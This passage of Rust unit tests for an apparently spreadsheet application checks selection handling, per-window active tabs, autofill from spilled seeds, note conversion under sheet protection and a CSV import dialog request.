    for params in
        [json!({"range": "More!C3", "active": "invalid"}), json!({"range": "More!invalid"}), json!({"range": "More!C3", "active": "Data!C3"})]
    {
        assert!(s.execute("selection.set", params).is_err());
        let doc = s.doc().unwrap();
        assert_eq!(doc.wb.active_sheet(), 0);
        assert_eq!(doc.selection, initial);
        assert_eq!(doc.sheet_selections, remembered);
        assert!(!doc.is_dirty());
        assert_eq!(saved_chart_view(&mut s), (0, Some(0)));
    }

    assert_eq!(s.execute("selection.set", json!({"range": "More!C3", "active": "More!C3"})).unwrap()["active"], "C3");
    assert_eq!(saved_chart_view(&mut s), (1, None));
}

#[test]
fn switching_windows_preserves_each_active_tab_on_save() {
    let mut s = chart_active_session();
    s.execute("selection.set", json!({"cell": "B2"})).unwrap();
    let first = s.active_window().unwrap();
    let second = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("selection.set", json!({"cell": "C3"})).unwrap();
    s.show_window(first);
    assert_eq!(s.doc().unwrap().selection.a1(), "B2");
    assert_eq!(saved_chart_view(&mut s), (0, Some(0)), "passive restore");
    s.execute("window.activate", json!({"window": second})).unwrap();
    assert_eq!(s.doc().unwrap().selection.a1(), "C3");
    assert_eq!(saved_chart_view(&mut s), (0, Some(0)), "new window inherited the initial view");

    s.execute("edit.goTo", json!({"reference": "More!D4"})).unwrap();
    assert_eq!(saved_chart_view(&mut s), (1, None), "the second window chose a worksheet");
    s.execute("window.activate", json!({"window": first})).unwrap();
    assert_eq!(s.doc().unwrap().selection.a1(), "B2");
    assert_eq!(saved_chart_view(&mut s), (0, Some(0)), "the first window kept its chart");
    s.execute("window.activate", json!({"window": second})).unwrap();
    assert_eq!(s.doc().unwrap().selection.a1(), "D4");
    assert_eq!(saved_chart_view(&mut s), (1, None), "the second window kept its worksheet");
    assert!(!s.doc().unwrap().is_dirty());
}

#[test]
fn explicitly_activating_the_current_worksheet_clears_the_imported_chart_tab() {
    let mut s = Session::new();
    s.new_workbook();
    s.doc().unwrap().wb.active_sheet.set_imported_chart(Some(0));
    s.execute("selection.set", json!({"range": "C3:D4"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active_sheet.imported_chart(), Some(0));
    assert!(!s.doc().unwrap().is_dirty());

    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    let doc = s.doc().unwrap();
    assert_eq!(doc.wb.active_sheet.imported_chart(), None);
    assert_eq!(doc.selection.a1(), "C3:D4");
    assert!(!doc.is_dirty());
}

#[test]
fn fill_series_autofill_continues_the_seed_pattern() {
    // Issue #3951: type "autofill" extends the seed as a drag would (2, 4 -> 6, 8, 10, 12), not step one.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "2"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "4"})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "A1:A6", "direction": "columns", "type": "autofill"})).unwrap();
    let col: Vec<Value> = ["A1", "A2", "A3", "A4", "A5", "A6"].iter().map(|a| v(&s, a)).collect();
    assert_eq!(col, [2.0, 4.0, 6.0, 8.0, 10.0, 12.0].map(Value::Number));
    // A text seed continues too.
    s.execute("cell.set", json!({"cell": "B1", "input": "Item 9"})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "B1:B3", "direction": "columns", "type": "autofill"})).unwrap();
    assert_eq!(v(&s, "B3"), Value::from("Item 11"));
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "B3"), Value::Empty);
}

#[test]
fn fill_from_a_spilled_seed_matches_the_same_fill_from_typed_values() {
    // Issue #5393: a seed that is spilled (no stored cell) filled blanks and still reported success.
    let col = |s: &Session, c: &str, n: u32| (1..=n).map(|r| v(s, &format!("{c}{r}"))).collect::<Vec<_>>();
    let mut s = s();
    // One spilled seed value (B1 = 2) against a typed 2 in D1.
    s.execute("cell.set", json!({"cell": "A1", "input": "=SEQUENCE(1,2)"})).unwrap();
    s.execute("cell.set", json!({"cell": "D1", "input": "2"})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "B1:B3", "direction": "columns", "type": "autofill"})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "D1:D3", "direction": "columns", "type": "autofill"})).unwrap();
    assert_eq!(col(&s, "B", 3), col(&s, "D", 3));
    assert_ne!(v(&s, "B3"), Value::Empty);
    assert_eq!((v(&s, "A1"), v(&s, "B1")), (Value::Number(1.0), Value::Number(2.0)), "A1 still spills");
    s.execute("edit.undo", json!({})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(col(&s, "B", 3), [Value::Number(2.0), Value::Empty, Value::Empty]);
    assert_eq!(v(&s, "A1"), Value::Number(1.0));
    // Two spilled seed values (4, 6, below the formula in F1) continue the pattern as typed ones do.
    s.execute("cell.set", json!({"cell": "F1", "input": "=SEQUENCE(3,1,2,2)"})).unwrap();
    s.execute("cell.set", json!({"cell": "H2", "input": "4"})).unwrap();
    s.execute("cell.set", json!({"cell": "H3", "input": "6"})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "H2:H6", "direction": "columns", "type": "autofill"})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "F2:F6", "direction": "columns", "type": "autofill"})).unwrap();
    assert_eq!(col(&s, "F", 6)[1..], col(&s, "H", 6)[1..]);
    assert_eq!(v(&s, "F6"), Value::Number(12.0));
    assert_eq!(v(&s, "F1"), Value::Number(2.0), "F1 still spills");
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(col(&s, "F", 6), [2.0, 4.0, 6.0].map(Value::Number).into_iter().chain(std::iter::repeat_n(Value::Empty, 3)).collect::<Vec<_>>());
    // The fill handle reads the spilled source the same way.
    s.execute("edit.autoFill", json!({"source": "F2:F3", "target": "F2:F6"})).unwrap();
    assert_eq!(col(&s, "F", 6)[1..], col(&s, "H", 6)[1..]);
    assert_eq!(v(&s, "F1"), Value::Number(2.0));
    // A spilled seed that also carries formatting has a stored (empty, styled) cell: same result.
    let bold = |s: &Session, a: &str| {
        let d = s.doc().unwrap();
        d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse(a).unwrap())).font.bold
    };
    s.execute("cell.set", json!({"cell": "J1", "input": "=SEQUENCE(1,2)"})).unwrap();
    s.execute("home.bold", json!({"range": "K1", "on": true})).unwrap();
    s.execute("cell.set", json!({"cell": "M1", "input": "2"})).unwrap();
    s.execute("home.bold", json!({"range": "M1", "on": true})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "M1:M3", "direction": "columns", "type": "autofill"})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "K1:K3", "direction": "columns", "type": "autofill"})).unwrap();
    assert_eq!(col(&s, "K", 3), col(&s, "M", 3));
    assert_ne!(v(&s, "K3"), Value::Empty);
    assert_eq!(["K2", "K3"].map(|a| bold(&s, a)), ["M2", "M3"].map(|a| bold(&s, a)));
    assert_eq!(v(&s, "J1"), Value::Number(1.0), "J1 still spills");
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(col(&s, "K", 3)[1..], [Value::Empty, Value::Empty]);
    s.execute("edit.autoFill", json!({"source": "K1", "target": "K1:K3"})).unwrap();
    assert_eq!(col(&s, "K", 3), col(&s, "M", 3));
    assert_eq!(["K2", "K3"].map(|a| bold(&s, a)), ["M2", "M3"].map(|a| bold(&s, a)));
    // Formatting on the whole column reaches the filled cells too.
    s.execute("cell.set", json!({"cell": "O1", "input": "=SEQUENCE(1,2)"})).unwrap();
    s.execute("home.bold", json!({"range": "P:P", "on": true})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().cell(CellRef::parse("P1").unwrap()).is_none(), "P1 has no stored cell");
    s.execute("edit.autoFill", json!({"source": "P1", "target": "P1:P3"})).unwrap();
    assert_ne!(v(&s, "P3"), Value::Empty);
    assert_eq!(["P2", "P3"].map(|a| bold(&s, a)), [true, true]);
}

#[test]
fn convert_to_comments_respects_sheet_protection() {
    // #5392: converting notes changes them, so a protected sheet with notes refuses it.
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Open"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    // No notes on the protected sheet: nothing to refuse, the other sheet converts.
    s.execute("review.newNote", json!({"sheet": "Open", "cell": "A1", "text": "N"})).unwrap();
    assert_eq!(s.execute("review.convertToComments", json!({})).unwrap()["converted"], 1);
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("review.newNote", json!({"cell": "B1", "text": "Original"})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    let undo_len = s.doc().unwrap().undo.len();
    assert!(s.execute("review.convertToComments", json!({})).is_err());
    assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before));
    assert_eq!(s.doc().unwrap().undo.len(), undo_len);
    s.execute("review.unprotectSheet", json!({})).unwrap();
    assert_eq!(s.execute("review.convertToComments", json!({})).unwrap()["converted"], 1);
}

#[test]
fn get_data_without_a_file_asks_for_one_with_the_import_options() {
    let mut s = Session::new();
    s.new_workbook();
    s.execute("data.fromTextCsv", json!({"delimiter": ";", "sheet": "Sales"})).unwrap();
    let requests = s.take_ui_requests();
    let [crate::UiRequest::Dialog(name, p)] = requests.as_slice() else { panic!("expected one dialog request") };
    assert_eq!((name.as_str(), &p["delimiter"], &p["sheet"]), ("getData", &json!(";"), &json!("Sales")));
}
